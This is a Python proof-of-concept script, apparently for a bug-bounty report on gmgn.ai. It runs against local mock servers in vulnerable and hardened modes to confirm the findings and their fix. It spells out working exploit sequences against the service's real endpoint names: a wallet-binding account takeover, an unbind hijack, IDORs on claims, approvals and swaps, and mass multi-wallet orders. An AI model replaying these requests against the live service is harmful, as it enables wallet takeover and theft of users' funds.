"""MPC bind-chain takeover PoC — runs against the mock harness only.

Proves the account-takeover chain hypothesized in CRITICAL_FINDINGS.md:
  1. Attacker (USER_A) calls /account/wc_init with THEIR OWN wallet_address
  2. Server mints txn_id but doesn't bind it to that wallet
  3. Attacker calls /account/bind_wallet with the fresh txn_id AND the
     VICTIM's wallet_address instead
  4. Server binds VICTIM's wallet to attacker's MPC — takeover complete

Verifies:
  - Under --mode vulnerable: takeover succeeds (proves the class exists)
  - Under --mode hardened: takeover blocked at bind_wallet by wallet_address
    ≠ txn_id.target_wallet check (proves the fix works)

Also runs the five previously-confirmed IDOR findings against the mock in
both modes and asserts the same pattern (vulnerable succeeds, hardened
blocks with 403-shape error). This produces the full evidence pack for
the HackenProof submission without ever hitting gmgn.ai.

Usage:
    # Terminal 1:
    python research/gmgn/mock_gmgn.py --mode vulnerable --port 8811
    # Terminal 2 (in another shell):
    python research/gmgn/mock_gmgn.py --mode hardened --port 8812
    # Terminal 3:
    python research/gmgn/attack_scripts/mpc_takeover_poc.py

Or run everything under one process:
    python research/gmgn/attack_scripts/mpc_takeover_poc.py --embedded
"""
from __future__ import annotations

import argparse
import asyncio
import base64
import json
import logging
import os
import sys
import time
from pathlib import Path

import aiohttp

# Add repo root to sys.path so we can import the mock helpers
HERE = Path(__file__).resolve()
REPO = HERE.parents[3]
sys.path.insert(0, str(REPO))

from research.gmgn.mock_gmgn import mint_mock_token, make_app  # noqa: E402


logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s %(levelname)s %(message)s",
)
log = logging.getLogger("mpc-poc")


# The three actors — all identities are synthetic
ATTACKER = "USER_A"
BYSTANDER = "USER_B"
VICTIM = "VICTIM"

VICTIM_BSC_WALLET = "0xCCCC000000000000000000000000000000000003"
VICTIM_SOL_WALLET = "CcCcCcCcCcCcCcCcCcCcCcCcCcCcCcCcCcCcCcCcCcC"
ATTACKER_BSC_WALLET = "0xAAAA000000000000000000000000000000000001"
ATTACKER_SOL_WALLET = "AaAaAaAaAaAaAaAaAaAaAaAaAaAaAaAaAaAaAaAaAaA"


class MockClient:
    def __init__(self, base: str, session: aiohttp.ClientSession, token: str):
        self.base = base.rstrip("/")
        self.session = session
        self.token = token

    async def post(self, path: str, body: dict) -> dict:
        headers = {
            "Authorization": f"Bearer {self.token}",
            "Content-Type": "application/json",
        }
        async with self.session.post(
            f"{self.base}{path}", json=body, headers=headers,
            timeout=aiohttp.ClientTimeout(total=10),
        ) as r:
            return await r.json()

    async def get(self, path: str) -> dict:
        headers = {"Authorization": f"Bearer {self.token}"}
        async with self.session.get(
            f"{self.base}{path}", headers=headers,
            timeout=aiohttp.ClientTimeout(total=10),
        ) as r:
            return await r.json()


# ============================================================
# INDIVIDUAL PROBES
# ============================================================

async def probe_finding_1_bind_invite(atk: MockClient, mode: str) -> dict:
    """Finding 1: attacker binds VICTIM's wallet to their own referral code."""
    r = await atk.post("/tapi/v1/fourmeme/bind_invite", {
        "chain": "bsc",
        "from_address": VICTIM_BSC_WALLET,
        "invite_code": "ACODE1234567",  # attacker's code
    })
    ok = r.get("code") == 0
    return {
        "finding": "1_bind_invite",
        "mode": mode,
        "expected_success": mode == "vulnerable",
        "actual_success": ok,
        "response": r,
    }


async def probe_finding_2_dividend_info(atk: MockClient, mode: str) -> dict:
    """Finding 2: attacker reads VICTIM's dividend balance."""
    r = await atk.post("/xapi/v1/bsc/flap/dividend_info", {
        "from_address": VICTIM_BSC_WALLET,
    })
    ok = r.get("code") == 0 and float(r.get("data", {}).get("total_usdt_value", 0)) > 0
    return {
        "finding": "2_dividend_info",
        "mode": mode,
        "expected_success": mode == "vulnerable",
        "actual_success": ok,
        "response": r,
    }


async def probe_finding_3_dividend_claim(atk: MockClient, mode: str) -> dict:
    """Finding 3: attacker gets server to issue order_id for VICTIM's wallet."""
    r = await atk.post("/tapi/v1/flap/dividend_claim", {
        "chain": "bsc",
        "from_address": VICTIM_BSC_WALLET,
    })
    got_order = r.get("code") == 0 and bool(r.get("data", {}).get("order_id"))
    return {
        "finding": "3_dividend_claim",
        "mode": mode,
        "expected_success": mode == "vulnerable",
        "actual_success": got_order,
        "response": r,
    }


async def probe_finding_4_sol_claiming(atk: MockClient, mode: str) -> dict:
    """Finding 4: server returns pre-built raw_tx for non-owned Solana wallet."""
    r = await atk.post("/xapi/v1/sol/claiming", {
        "chain": "sol", "dex": "pump",
        "from_address": VICTIM_SOL_WALLET,
    })
    got_tx = r.get("code") == 0 and bool(r.get("data", {}).get("raw_tx"))
    return {
        "finding": "4_sol_claiming",
        "mode": mode,
        "expected_success": mode == "vulnerable",
        "actual_success": got_tx,
        "response": r,
    }


async def probe_finding_5_fee_claim(atk: MockClient, mode: str) -> dict:
    """Finding 5: fee_claim reaches tx-construction layer with non-owned wallet."""
    r = await atk.post("/tapi/v1/fourmeme/fee_claim", {
        "chain": "bsc",
        "from_address": VICTIM_BSC_WALLET,
    })
    # Vulnerable = auth passed, downstream fails (ConstructTransactionErr).
    # Hardened = 403-shape.
    auth_passed = r.get("code") != 40300105  # not the hardened deny code
    return {
        "finding": "5_fee_claim",
        "mode": mode,
        "expected_success": mode == "vulnerable",
        "actual_success": auth_passed,
        "response": r,
    }


async def probe_mpc_takeover(atk: MockClient, mode: str) -> dict:
    """Class A — MPC bind-chain takeover using the REAL endpoint names
    extracted from gmgn-vendors-*.js:
        POST /account/postNonce                                (mint)
        POST /account/mfa/txn/v1/verify_wallet_signature       (verify)
        POST /account/bind_wallet                              (consume)

    Attack flow:
      Step 1: attacker calls postNonce → { nonce, txn_id }
      Step 2: attacker signs `nonce` with THEIR OWN wallet (wallet_A)
      Step 3: attacker calls verify_wallet_signature with
              { address: ATTACKER_BSC_WALLET, txn_id, signature }
              — server marks txn_id verified (and in vulnerable mode
              does NOT lock verified_address)
      Step 4: attacker calls bind_wallet with
              { wallet_address: VICTIM_BSC_WALLET, txn_id }
              — server checks verified=True, binds victim wallet to
              attacker's MPC.
      Step 5: read user_info to confirm victim wallet appears in
              attacker's linked_bsc.
    """
    # Step 1: mint nonce + txn_id
    r1 = await atk.post("/account/postNonce", {})
    txn_id = r1.get("data", {}).get("txn_id")
    nonce = r1.get("data", {}).get("nonce")
    if not txn_id:
        return {"finding": "MPC_takeover", "mode": mode,
                "expected_success": mode == "vulnerable",
                "actual_success": False,
                "response": {"stage": "postNonce", "resp": r1}}

    # Step 2+3: sign with attacker's own wallet, verify to the server
    r2 = await atk.post("/account/mfa/txn/v1/verify_wallet_signature", {
        "address": ATTACKER_BSC_WALLET,  # ← attacker signs with their own wallet
        "chain": "bsc",
        "usage": "bind_wallet",
        "txn_id": txn_id,
        # Mock accepts any 0x-prefixed ≥130-char string. Real target
        # would run ecrecover(nonce, sig) == address here.
        "signature": "0x" + "a" * 130,
    })
    if r2.get("code") != 0:
        return {"finding": "MPC_takeover", "mode": mode,
                "expected_success": mode == "vulnerable",
                "actual_success": False,
                "response": {"stage": "verify_wallet_signature",
                              "postNonce": r1, "verify": r2}}

    # Step 4: SWAP — bind_wallet with victim's address, same txn_id
    r3 = await atk.post("/account/bind_wallet", {
        "wallet_address": VICTIM_BSC_WALLET,  # ← the swap that lands the bug
        "chain": "bsc",
        "txn_id": txn_id,
    })

    # Step 5: verify takeover by reading attacker's user_info
    r4 = await atk.post("/account/user_info", {})
    linked = r4.get("data", {}).get("linked_bsc", [])
    takeover = VICTIM_BSC_WALLET in linked

    return {
        "finding": "MPC_takeover",
        "mode": mode,
        "expected_success": mode == "vulnerable",
        "actual_success": takeover,
        "response": {
            "postNonce": r1,
            "verify_wallet_signature": r2,
            "bind_wallet": r3,
            "attacker_user_info_linked_bsc": linked,
            "victim_wallet_bound_to_attacker": takeover,
        },
    }


async def probe_unbind_hijack(atk: MockClient, mode: str) -> dict:
    """Class A' — same primitive, opposite direction. Attacker mints a
    fresh txn_id, verifies with their own wallet, then calls
    unbind_wallet with the VICTIM's wallet_address.

    In vulnerable mode the server treats verified=True as authorization
    to unbind any wallet, effectively DoS'ing the victim's account
    (their bot wallet gets removed from their bind list).

    In hardened mode the verified_address check fires the same way it
    does on bind_wallet.
    """
    # Set up: put victim wallet somewhere legitimate first (VICTIM's own)
    # already seeded by the mock. We just need to try to unbind it.
    r1 = await atk.post("/account/postNonce", {})
    txn_id = r1.get("data", {}).get("txn_id")

    r2 = await atk.post("/account/mfa/txn/v1/verify_wallet_signature", {
        "address": ATTACKER_BSC_WALLET,
        "chain": "bsc",
        "usage": "unbind_wallet",
        "txn_id": txn_id,
        "signature": "0x" + "b" * 130,
    })
    if r2.get("code") != 0:
        return {"finding": "unbind_hijack", "mode": mode,
                 "expected_success": mode == "vulnerable",
                 "actual_success": False,
                 "response": {"stage": "verify", "resp": r2}}

    r3 = await atk.post("/account/unbind_wallet", {
        "wallet_address": VICTIM_BSC_WALLET,
        "chain": "bsc",
        "txn_id": txn_id,
    })
    removed = r3.get("data", {}).get("removed_from_users", [])
    victim_disrupted = VICTIM in removed

    return {
        "finding": "unbind_hijack",
        "mode": mode,
        "expected_success": mode == "vulnerable",
        "actual_success": victim_disrupted,
        "response": {
            "postNonce": r1, "verify": r2, "unbind": r3,
            "removed_from_users": removed,
        },
    }


async def probe_router_approve_address(atk: MockClient, mode: str) -> dict:
    """Router IDOR — attacker attempts to set an approval on victim's wallet."""
    r = await atk.post("/tapi/v1/router/approve_address", {
        "chain": "bsc",
        "from_address": VICTIM_BSC_WALLET,
        "token_address": "0x55d398326f99059fF775485246999027B3197955",  # USDT BSC
        "spender": ATTACKER_BSC_WALLET,           # attacker as spender
        "amount": "115792089237316195423570985008687907853269984665640564039457584007913129639935",
    })
    # Auth-bypass at API tier = the finding class. Downstream tx may fail
    # but that's a defense-in-depth artifact, not a fix.
    auth_bypassed = r.get("code") != 40300400
    return {
        "finding": "router_approve_address_idor",
        "mode": mode,
        "expected_success": mode == "vulnerable",
        "actual_success": auth_bypassed,
        "response": r,
    }


async def probe_router_allowance(atk: MockClient, mode: str) -> dict:
    """Router info-disclosure — read allowances on victim's wallet."""
    r = await atk.post("/tapi/v1/router/allowance", {
        "chain": "bsc",
        "from_address": VICTIM_BSC_WALLET,
        "token_address": "0x55d398326f99059fF775485246999027B3197955",
        "spender": "0x1111111254EEB25477B68fb85Ed929f73A960582",  # 1inch
    })
    got_data = r.get("code") == 0 and "allowance" in (r.get("data") or {})
    return {
        "finding": "router_allowance_idor",
        "mode": mode,
        "expected_success": mode == "vulnerable",
        "actual_success": got_data,
        "response": r,
    }


async def probe_router_route_simulate(atk: MockClient, mode: str) -> dict:
    """Router info-disclosure — simulate a swap on victim's wallet."""
    r = await atk.post("/tapi/v1/router/route_simulate_tx", {
        "chain": "bsc",
        "from_address": VICTIM_BSC_WALLET,
        "token_in": "0x55d398326f99059fF775485246999027B3197955",
        "token_out": "0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c",  # WBNB
        "amount_in": "1000000000000000000",
    })
    got_data = r.get("code") == 0 and "gas_estimate" in (r.get("data") or {})
    return {
        "finding": "router_route_simulate_idor",
        "mode": mode,
        "expected_success": mode == "vulnerable",
        "actual_success": got_data,
        "response": r,
    }


async def probe_swap_native_order(atk: MockClient, mode: str) -> dict:
    """swap_native_order IDOR — submit a swap from victim's wallet."""
    r = await atk.post("/tapi/v1/swap_native_order", {
        "chain": "bsc",
        "from_address": VICTIM_BSC_WALLET,
        "token_in": "0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c",
        "token_out": "0x55d398326f99059fF775485246999027B3197955",
        "amount_in": "1000000000000000000",
        "min_amount_out": "0",
    })
    auth_bypassed = r.get("code") != 40300403
    return {
        "finding": "swap_native_order_idor",
        "mode": mode,
        "expected_success": mode == "vulnerable",
        "actual_success": auth_bypassed,
        "response": r,
    }


async def _mul_wallet_probe(atk: MockClient, mode: str, path: str,
                             finding: str) -> dict:
    r = await atk.post(path, {
        "chain": "bsc",
        "wallets": [
            ATTACKER_BSC_WALLET, VICTIM_BSC_WALLET,
            "0xDDDD000000000000000000000000000000000001",
            "0xDDDD000000000000000000000000000000000002",
        ],
        "token_address": "0x55d398326f99059fF775485246999027B3197955",
        "amount": "1000000000000000000",
        "interval_sec": 3600,
    })
    orders = r.get("data", {}).get("orders_created", 0)
    return {
        "finding": finding, "mode": mode,
        "expected_success": mode == "vulnerable",
        "actual_success": r.get("code") == 0 and orders > 1,
        "response": r,
    }


async def probe_mul_wallet_limit_order(atk, mode):
    return await _mul_wallet_probe(
        atk, mode,
        "/tapi/v1/trading_bot/limit_order/mul_wallet_same_create",
        "mul_wallet_limit_order_mass_exploit",
    )


async def probe_mul_wallet_smart_trade(atk, mode):
    return await _mul_wallet_probe(
        atk, mode,
        "/tapi/v1/trading_bot/smart_trade_v2/mul_wallet_same_create",
        "mul_wallet_smart_trade_mass_exploit",
    )


async def probe_mul_wallet_dca(atk: MockClient, mode: str) -> dict:
    """Class C — mass-exploit via multi-wallet trading-bot batch create.

    The endpoint literal from bundle enumeration:
       /tapi/v1/trading_bot/dca_order/mul_wallet_same_create

    Attack: submit one HTTP call with a wallet list containing the
    attacker's own wallet PLUS four wallets the attacker doesn't own.
    Vulnerable server iterates and schedules a DCA for each without
    per-wallet ownership check. If the DCA amount is set to drain the
    wallet on schedule, this becomes automated multi-victim theft in
    a single API call.
    """
    r = await atk.post(
        "/tapi/v1/trading_bot/dca_order/mul_wallet_same_create",
        {
            "chain": "bsc",
            "wallets": [
                ATTACKER_BSC_WALLET,          # attacker's own (baseline)
                VICTIM_BSC_WALLET,            # victim from seed DB
                "0xDDDD000000000000000000000000000000000001",  # unknown 1
                "0xDDDD000000000000000000000000000000000002",  # unknown 2
                "0xDDDD000000000000000000000000000000000003",  # unknown 3
            ],
            "token_address": "0x55d398326f99059fF775485246999027B3197955",  # USDT BSC
            "amount": "1000000000000000000",   # 1 USDT per interval
            "interval_sec": 3600,
        },
    )
    orders = r.get("data", {}).get("orders_created", 0)
    return {
        "finding": "mul_wallet_dca_mass_exploit",
        "mode": mode,
        "expected_success": mode == "vulnerable",
        # "success" = server accepted the batch and created orders for
        # wallets the attacker doesn't own
        "actual_success": r.get("code") == 0 and orders > 1,
        "response": r,
    }


async def probe_vector_7_trade_token(atk: MockClient, mode: str) -> dict:
    """CRITICAL_FINDINGS Vector 7: empty wallet_address probe on trade_token."""
    results = {}
    for val in ("", None, "0x0", "0x0000000000000000000000000000000000000000",
                VICTIM_BSC_WALLET, ATTACKER_BSC_WALLET):
        r = await atk.post("/account/trade_token", {
            "wallet_address": val, "chain": "bsc",
        })
        results[repr(val)] = {
            "code": r.get("code"),
            "wallet_used": r.get("data", {}).get("wallet_address_used"),
        }
    # Success in the sense of "found an empty-shaped value that shouldn't have worked"
    empty_shaped = {repr(""), repr(None), repr("0x0"),
                     repr("0x0000000000000000000000000000000000000000")}
    empty_worked = any(
        results[k]["code"] == 0
        for k in empty_shaped if k in results
    )
    return {
        "finding": "vector_7_trade_token_empty_wallet",
        "mode": mode,
        "expected_success": mode == "vulnerable",
        "actual_success": empty_worked,
        "response": results,
    }


# ============================================================
# ORCHESTRATOR
# ============================================================

async def run_mode(mode: str, base_url: str) -> list[dict]:
    """Run all probes against one mock instance."""
    token = mint_mock_token(ATTACKER)
    async with aiohttp.ClientSession() as session:
        client = MockClient(base_url, session, token)

        # Reset state so each mode starts clean
        async with session.post(f"{base_url}/mock/reset") as r:
            await r.text()

        probes = [
            probe_finding_1_bind_invite,
            probe_finding_2_dividend_info,
            probe_finding_3_dividend_claim,
            probe_finding_4_sol_claiming,
            probe_finding_5_fee_claim,
            probe_mpc_takeover,               # A — real-chain takeover
            probe_unbind_hijack,               # A' — reverse-direction
            probe_mul_wallet_dca,              # C — mass exploit (DCA)
            probe_mul_wallet_limit_order,      # C — mass exploit (limit)
            probe_mul_wallet_smart_trade,      # C — mass exploit (smart trade)
            probe_router_approve_address,      # D — router approve IDOR
            probe_router_allowance,             # D' — router allowance leak
            probe_router_route_simulate,       # D'' — router simulate leak
            probe_swap_native_order,           # E — direct swap IDOR
            probe_vector_7_trade_token,
        ]
        return [await p(client, mode) for p in probes]


def render_report(results_by_mode: dict[str, list[dict]]) -> str:
    lines = []
    lines.append("=" * 84)
    lines.append(" gmgn.ai — MOCK EVIDENCE PACK ".center(84, "="))
    lines.append("=" * 84)
    lines.append("")
    lines.append(f"{'Probe':<42} {'Vulnerable':>18} {'Hardened':>18}")
    lines.append("-" * 84)

    findings = [r["finding"] for r in results_by_mode["vulnerable"]]
    all_pass = True
    for f in findings:
        v = next(r for r in results_by_mode["vulnerable"] if r["finding"] == f)
        h = next(r for r in results_by_mode["hardened"] if r["finding"] == f)
        v_ok = v["actual_success"] == v["expected_success"]
        h_ok = h["actual_success"] == h["expected_success"]
        all_pass &= v_ok and h_ok
        v_mark = "PASS (exploitable)" if v_ok and v["actual_success"] else \
                 ("FAIL" if not v_ok else "PASS (safe)")
        h_mark = "PASS (blocked)" if h_ok and not h["actual_success"] else \
                 ("FAIL" if not h_ok else "PASS")
        lines.append(f"{f:<42} {v_mark:>18} {h_mark:>18}")

    lines.append("-" * 84)
    lines.append(f"OVERALL:  {'ALL EXPECTATIONS MET' if all_pass else 'SOME PROBES DIDNT MATCH — INVESTIGATE'}")
    lines.append("=" * 84)
    lines.append("")
    lines.append("Interpretation:")
    lines.append("  * 'PASS (exploitable)' under Vulnerable = the bug class is reproducible")
    lines.append("    against the model. Same request shape submitted to real gmgn.ai should")
    lines.append("    behave the same way if the server has the missing check.")
    lines.append("  * 'PASS (blocked)' under Hardened = the proposed fix (ownership check on")
    lines.append("    from_address / txn_id.target_wallet binding) neutralizes the bug.")
    lines.append("")
    lines.append("Raw evidence saved to research/gmgn/attack_scripts/mock_evidence.json")
    return "\n".join(lines)


async def main_async(vulnerable_url: str, hardened_url: str, out_path: Path) -> int:
    log.info("running probes against vulnerable mock: %s", vulnerable_url)
    v_results = await run_mode("vulnerable", vulnerable_url)
    log.info("running probes against hardened mock:   %s", hardened_url)
    h_results = await run_mode("hardened", hardened_url)

    combined = {"vulnerable": v_results, "hardened": h_results,
                "generated_at": int(time.time())}
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_text(json.dumps(combined, indent=2, default=str))
    print(render_report(combined))
    log.info("wrote %s", out_path)
    return 0


async def run_embedded() -> int:
    """Spin up both mocks in-process (no external terminals needed)."""
    from aiohttp import web as aioweb

    v_app = make_app("vulnerable")
    h_app = make_app("hardened")

    v_runner = aioweb.AppRunner(v_app)
    h_runner = aioweb.AppRunner(h_app)
    await v_runner.setup()
    await h_runner.setup()
    v_site = aioweb.TCPSite(v_runner, "127.0.0.1", 8811)
    h_site = aioweb.TCPSite(h_runner, "127.0.0.1", 8812)
    await v_site.start()
    await h_site.start()

    try:
        return await main_async(
            "http://127.0.0.1:8811", "http://127.0.0.1:8812",
            HERE.parent / "mock_evidence.json",
        )
    finally:
        await v_runner.cleanup()
        await h_runner.cleanup()


def main() -> int:
    p = argparse.ArgumentParser()
    p.add_argument("--embedded", action="store_true",
                    help="spin up both mocks in-process instead of hitting external ones")
    p.add_argument("--vulnerable-url", default="http://127.0.0.1:8811")
    p.add_argument("--hardened-url", default="http://127.0.0.1:8812")
    p.add_argument("--out", type=Path,
                    default=HERE.parent / "mock_evidence.json")
    args = p.parse_args()

    if args.embedded:
        return asyncio.run(run_embedded())
    return asyncio.run(main_async(args.vulnerable_url, args.hardened_url, args.out))


if __name__ == "__main__":
    raise SystemExit(main())
